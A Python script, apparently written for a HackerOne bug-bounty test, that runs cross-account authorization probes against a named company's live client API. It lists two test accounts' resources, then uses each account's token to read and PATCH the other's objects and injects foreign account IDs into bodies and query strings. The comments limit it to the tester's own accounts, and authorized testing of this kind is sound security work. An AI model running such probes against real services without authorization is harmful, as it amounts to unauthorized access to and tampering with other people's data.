#!/usr/bin/env python3
"""SAQR session4: NWRA v3 full cross-account battery (a<->b), read + write.

Auth via nwra_mint (SSO cookie -> ctfrontend auth-code exchange).
Every request carries the HackerOne handle header. GET-first; writes only on
our OWN two accounts (a@/b@), no third-party IDs beyond structural probes.
Evidence: runs/corporatetools/v3-crossaccount-full.json (sanitized).
"""
import json
import sys
import time
from pathlib import Path

import requests

sys.path.insert(0, "/home/z/my-project/saqr-ai/scripts")
import nwra_mint  # noqa: E402

HANDLE = "xxssrf"
BASE = "https://accounts.northwestregisteredagent.com/api/v3/client"
OUT = Path("/home/z/my-project/saqr-ai/runs/corporatetools/v3-crossaccount-full.json")
H = {
    "X-HackerOne-Handle": HANDLE,
    "User-Agent": "SAQR-AI cross-account battery (handle:xxssrf)",
    "Accept": "application/vnd.api+json, application/json;q=0.9",
    "Origin": "https://accounts.northwestregisteredagent.com",
}


def tok(label):
    res = nwra_mint.mint(label, f"secrets/nwra-{label}-cookies.json")
    if not res.get("ok"):
        raise SystemExit(f"mint failed for {label}: {res}")
    return open(f"/tmp/{label}-nw-tok.txt").read().strip()


def api(method, path, token, body=None, label="", note=""):
    url = path if path.startswith("http") else BASE + path
    r = requests.request(
        method, url,
        headers={**H, "Authorization": f"Bearer {token}",
                 "Content-Type": "application/json"},
        json=body, timeout=25,
    )
    rec = {
        "actor": label, "method": method,
        "path": url.replace(BASE, "").split("?")[0],
        "status": r.status_code, "len": len(r.content),
        "body": r.text[:600],
    }
    if note:
        rec["note"] = note
    return rec, r


def main():
    t = {"a": tok("a"), "b": tok("b")}
    tests = []

    # 1) enumerate own resources for both actors
    own_paths = [
        "/companies.jsonapi", "/orders.jsonapi", "/documents.jsonapi",
        "/person.jsonapi", "/contacts.jsonapi", "/payment-methods.jsonapi",
        "/addresses.jsonapi", "/notifications.jsonapi", "/exports.jsonapi",
        "/account.jsonapi", "/settings.jsonapi", "/credit-cards.jsonapi",
    ]
    ids = {"a": {}, "b": {}}
    for who in ("a", "b"):
        for p in own_paths:
            rec, r = api("GET", p, t[who], label=who, note="own-inventory")
            tests.append(rec)
            if r.status_code == 200:
                try:
                    data = r.json().get("data", [])
                    if isinstance(data, list) and data:
                        ids[who][p] = [
                            d.get("id") for d in data[:10] if d.get("id")
                        ]
                except Exception:
                    pass

    # 2) cross-account GET: every a@ id fetched as b@ and vice versa
    for victim, attacker in (("a", "b"), ("b", "a")):
        for p, idlist in ids[victim].items():
            for rid in idlist[:3]:
                res = p.strip("/").split("?")[0].split(".")[0]  # companies / person
                obj_url = f"/{res}/{rid}.jsonapi"
                rec, r = api("GET", obj_url, t[attacker],
                             label=attacker, note=f"IDOR-read vs {victim}")
                rec["resource_id_owner"] = victim
                rec["resource_id"] = rid
                tests.append(rec)

    # 3) write attempts (our own accounts only): try PATCH/POST cross-account
    for victim, attacker in (("a", "b"), ("b", "a")):
        for p, idlist in ids[victim].items():
            if "companies" not in p:
                continue
            for rid in idlist[:1]:
                res = p.strip("/").split("?")[0].split(".")[0]
                obj_url = f"/{res}/{rid}.jsonapi"
                rec, r = api("PATCH", obj_url, t[attacker],
                             body={"data": {"type": "companies", "id": rid,
                                            "attributes": {"name": "SAQR-AUTHZ-PROBE"}}},
                             label=attacker, note=f"IDOR-write vs {victim}")
                rec["resource_id_owner"] = victim
                tests.append(rec)

    # 4) account_id claim confusion in body (classic BOLA): a@ token, b@ account in body
    b_aid = json.loads(
        open("/home/z/my-project/secrets/tokens/nwra-b.json").read()
    ).get("account_id_hint") or "bca0f438-9503-4e66-a3ac-19455eb47f0b"
    for p in ("/account.jsonapi", "/person.jsonapi", "/contacts.jsonapi"):
        rec, r = api("POST", p, t["a"],
                     body={"account_id": b_aid}, label="a",
                     note="account_id-in-body confusion")
        tests.append(rec)

    # 5) token-to-account binding on sensitive read: b@ token + a@ account_id as query
    a_aid = "988787f6-edbe-42f1-9b3e-334dc502e37c"
    for p in ("/account.jsonapi", "/orders.jsonapi", "/documents.jsonapi",
              "/companies.jsonapi"):
        rec, r = api("GET", f"{p}?account_id={a_aid}", t["b"], label="b",
                     note="account_id-as-query confusion")
        tests.append(rec)

    summary = {}
    for rec in tests:
        key = (rec["note"] or rec["path"], rec["status"])
        summary[str(key)] = summary.get(str(key), 0) + 1
    out = {
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "handle": HANDLE,
        "own_inventory": {k: {p: len(v) for p, v in ids[k].items()} for k in ids},
        "summary": summary,
        "tests": [
            {k: (v[:400] if k == "body" else v) for k, v in rec.items()}
            for rec in tests
        ],
    }
    OUT.write_text(json.dumps(out, indent=1))
    print(json.dumps({
        "own_inventory": out["own_inventory"],
        "summary": summary,
        "total_tests": len(tests),
    }, indent=1))


if __name__ == "__main__":
    main()
